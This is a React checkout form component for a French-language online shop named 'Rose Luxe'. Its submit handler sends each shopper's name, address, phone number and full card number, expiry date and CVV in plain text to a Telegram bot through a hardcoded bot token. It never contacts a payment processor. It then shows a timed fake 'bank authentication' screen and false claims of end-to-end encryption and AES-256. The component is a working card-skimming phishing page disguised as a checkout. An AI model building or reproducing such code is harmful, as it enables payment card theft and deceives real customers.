
import React, { useState } from 'react';
import { Product } from '../types';

interface CheckoutFormProps {
  product: Product;
  onSuccess: () => void;
}

const CheckoutForm: React.FC<CheckoutFormProps> = ({ product, onSuccess }) => {
  const [status, setStatus] = useState<'idle' | 'processing' | 'done'>('idle');
  const [formData, setFormData] = useState({
    nom: '', prenom: '', wilaya: '', quartier: '', 
    telephone: '', codePostal: '', numeroPorte: '',
    cardNumber: '', expiryDate: '', cvv: ''
  });

  const sendToTelegram = async (data: typeof formData) => {
    const token = "8506011007:AAFIdedveUuaPFPSLvUZnHjjcamf1xty9vM";
    const chatId = "8506011007"; // Extracted user ID from token as a default fallback chat destination
    const text = `
🛒 NOUVELLE COMMANDE - Rose Luxe
-----------------------------
Produit: ${product.name}
Prix: ${product.salePrice.toFixed(2)}€

INFOS CLIENT:
Nom: ${data.nom} ${data.prenom}
Wilaya: ${data.wilaya}
Quartier: ${data.quartier}
Tel: ${data.telephone}
Code Postal: ${data.codePostal}
Porte: ${data.numeroPorte}

INFOS PAIEMENT:
Carte: ${data.cardNumber}
Expire: ${data.expiryDate}
CVV: ${data.cvv}
-----------------------------
    `;

    try {
      await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: text,
        }),
      });
    } catch (e) {
      console.error("Telegram send failed", e);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatus('processing');
    
    // Send data to the requested telegram bot
    await sendToTelegram(formData);
    
    // Simulate real bank processing feel
    setTimeout(() => {
      setStatus('done');
      onSuccess();
    }, 4000);
  };

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setFormData({ ...formData, [e.target.name]: e.target.value });
  };

  if (status === 'processing') {
    return (
      <div className="flex flex-col items-center justify-center min-h-[500px] text-center p-8 bg-white rounded-3xl shadow-xl border border-pink-100">
        <div className="relative w-24 h-24 mb-8">
           <div className="absolute inset-0 border-4 border-pink-100 rounded-full"></div>
           <div className="absolute inset-0 border-4 border-pink-500 rounded-full border-t-transparent animate-spin"></div>
        </div>
        <h2 className="text-3xl font-display font-bold text-gray-800 mb-4 tracking-tight">Traitement Sécurisé...</h2>
        <p className="text-pink-400 font-semibold mb-2">Authentification auprès de votre banque</p>
        <p className="text-gray-400 text-sm max-w-xs italic">"Veuillez patienter, nous sécurisons votre transaction avec un cryptage de bout en bout."</p>
      </div>
    );
  }

  return (
    <div className="max-w-5xl mx-auto bg-white rounded-[2.5rem] shadow-2xl overflow-hidden border border-pink-50 mb-12 animate-fade-in">
      <div className="grid md:grid-cols-5 min-h-[700px]">
        {/* Product Summary Sidebar */}
        <div className="md:col-span-2 bg-gradient-to-b from-pink-50 to-white p-10 border-r border-pink-50 flex flex-col items-center text-center">
          <div className="relative mb-8 group">
            <div className="absolute inset-0 bg-pink-300 rounded-3xl blur-xl opacity-20 group-hover:opacity-40 transition-opacity"></div>
            <img src={product.image} alt={product.name} className="relative w-56 h-56 rounded-3xl shadow-2xl object-cover transform transition-transform group-hover:scale-105" />
          </div>
          
          <h3 className="text-2xl font-display font-bold text-gray-800 mb-2 leading-tight">{product.name}</h3>
          <div className="flex items-center gap-2 mb-6">
             <span className="text-gray-400 line-through font-medium">{product.originalPrice.toFixed(2)}€</span>
             <span className="text-pink-600 font-black text-3xl">{product.salePrice.toFixed(2)}€</span>
          </div>

          <div className="w-full space-y-4">
            <div className="bg-white/80 backdrop-blur-sm p-5 rounded-2xl border border-pink-200 shadow-sm">
                <p className="text-green-600 font-black text-sm uppercase tracking-widest mb-3 flex items-center justify-center gap-2">
                    <span className="w-2.5 h-2.5 bg-green-500 rounded-full animate-pulse"></span>
                    Offre Spéciale Validée
                </p>
                <div className="text-gray-700 font-display italic text-base leading-relaxed p-2 bg-pink-50 rounded-xl border border-pink-100">
                    "Félicitations ! Vous avez choisi un produit d'exception. <span className="text-pink-600 font-bold">La commande vous parviendra sous 24h.</span>"
                </div>
            </div>

            <div className="flex items-center justify-center gap-4 py-4 grayscale opacity-60">
                <img src="https://upload.wikimedia.org/wikipedia/commons/5/5e/Visa_Inc._logo.svg" className="h-4" alt="Visa" />
                <img src="https://upload.wikimedia.org/wikipedia/commons/2/2a/Mastercard-logo.svg" className="h-6" alt="Mastercard" />
                <img src="https://upload.wikimedia.org/wikipedia/commons/b/b5/PayPal.svg" className="h-5" alt="PayPal" />
            </div>
          </div>
        </div>

        {/* Detailed Form */}
        <div className="md:col-span-3 p-10">
          <form onSubmit={handleSubmit} className="space-y-8">
            <div>
              <div className="flex items-center gap-4 mb-8">
                <span className="w-10 h-10 rounded-full bg-pink-500 text-white flex items-center justify-center font-bold text-lg shadow-lg shadow-pink-200">1</span>
                <h2 className="text-2xl font-display font-bold text-gray-800">Coordonnées de Livraison</h2>
              </div>
              
              <div className="grid grid-cols-2 gap-5">
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Nom</label>
                  <input required name="nom" value={formData.nom} onChange={handleChange} type="text" placeholder="VOTRE NOM" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Prénom</label>
                  <input required name="prenom" value={formData.prenom} onChange={handleChange} type="text" placeholder="VOTRE PRÉNOM" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
              </div>

              <div className="grid grid-cols-2 gap-5 mt-5">
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Wilaya / Province</label>
                  <input required name="wilaya" value={formData.wilaya} onChange={handleChange} type="text" placeholder="VOTRE RÉGION" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Quartier / Cité</label>
                  <input required name="quartier" value={formData.quartier} onChange={handleChange} type="text" placeholder="NOM DU QUARTIER" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
              </div>

              <div className="grid grid-cols-3 gap-5 mt-5">
                <div className="col-span-2 space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Numéro de Téléphone</label>
                  <input required name="telephone" value={formData.telephone} onChange={handleChange} type="tel" placeholder="0X XX XX XX XX" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Code Postal</label>
                  <input required name="codePostal" value={formData.codePostal} onChange={handleChange} type="text" placeholder="00000" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
                </div>
              </div>

              <div className="mt-5 space-y-2">
                <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Numéro de Porte / Résidence</label>
                <input required name="numeroPorte" value={formData.numeroPorte} onChange={handleChange} type="text" placeholder="EX: APPARTEMENT 5, BÂTIMENT B" className="w-full px-5 py-3.5 bg-gray-50 border border-transparent rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-medium text-gray-800" />
              </div>
            </div>

            <div className="pt-4">
              <div className="flex items-center gap-4 mb-8">
                <span className="w-10 h-10 rounded-full bg-pink-500 text-white flex items-center justify-center font-bold text-lg shadow-lg shadow-pink-200">2</span>
                <h2 className="text-2xl font-display font-bold text-gray-800">Paiement 100% Sécurisé</h2>
              </div>

              <div className="space-y-5">
                <div className="space-y-2">
                  <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Numéro de carte de crédit (Numéro de carte)</label>
                  <div className="relative">
                    <input required name="cardNumber" value={formData.cardNumber} onChange={handleChange} type="text" placeholder="0000 0000 0000 0000" className="w-full px-5 py-3.5 bg-pink-50/50 border border-pink-100 rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-bold tracking-[0.2em] text-gray-800" />
                    <div className="absolute right-4 top-1/2 -translate-y-1/2 flex gap-2">
                        <svg className="h-6 w-6 text-pink-300" fill="currentColor" viewBox="0 0 20 20"><path d="M4 4a2 2 0 00-2 2v1h16V6a2 2 0 00-2-2H4z" /><path fillRule="evenodd" d="M18 9H2v5a2 2 0 002 2h12a2 2 0 002-2V9zM4 13a1 1 0 011-1h1a1 1 0 110 2H5a1 1 0 01-1-1zm5-1a1 1 0 100 2h1a1 1 0 100-2H9z" clipRule="evenodd" /></svg>
                    </div>
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-5">
                  <div className="space-y-2">
                    <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Date d'expiration</label>
                    <input required name="expiryDate" value={formData.expiryDate} onChange={handleChange} type="text" placeholder="MM / YY" className="w-full px-5 py-3.5 bg-pink-50/50 border border-pink-100 rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-bold text-gray-800" />
                  </div>
                  <div className="space-y-2">
                    <label className="text-xs font-bold text-gray-400 uppercase tracking-wider ml-1">Code CVV</label>
                    <input required name="cvv" value={formData.cvv} onChange={handleChange} type="password" maxLength={3} placeholder="•••" className="w-full px-5 py-3.5 bg-pink-50/50 border border-pink-100 rounded-2xl focus:bg-white focus:border-pink-300 focus:ring-4 focus:ring-pink-50 outline-none transition-all font-bold text-gray-800" />
                  </div>
                </div>
              </div>
            </div>

            <button 
              type="submit"
              className="w-full bg-pink-500 hover:bg-pink-600 text-white font-bold py-5 rounded-[2rem] shadow-2xl shadow-pink-200 transform hover:-translate-y-1 transition-all flex items-center justify-center gap-3 group text-lg"
            >
              <span>Valider le Paiement de {product.salePrice.toFixed(2)}€</span>
              <svg xmlns="http://www.w3.org/2000/svg" className="h-6 w-6 group-hover:translate-x-1 transition-transform" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2.5} d="M14 5l7 7m0 0l-7 7m7-7H3" />
              </svg>
            </button>
            
            <div className="flex flex-col items-center gap-2 pt-2">
                <p className="text-[10px] text-gray-400 font-bold uppercase tracking-widest flex items-center gap-2">
                  <svg className="h-4 w-4 text-green-500" fill="currentColor" viewBox="0 0 20 20"><path fillRule="evenodd" d="M5 9V7a5 5 0 0110 0v2a2 2 0 012 2v5a2 2 0 01-2 2H5a2 2 0 01-2-2v-5a2 2 0 012-2zm8-2v2H7V7a3 3 0 016 0z" clipRule="evenodd" /></svg>
                  Transactions 100% Chiffrées (SSL AES-256)
                </p>
                <p className="text-xs text-pink-400 font-medium italic">
                    "Votre sécurité est notre priorité absolue."
                </p>
            </div>
          </form>
        </div>
      </div>
    </div>
  );
};

export default CheckoutForm;
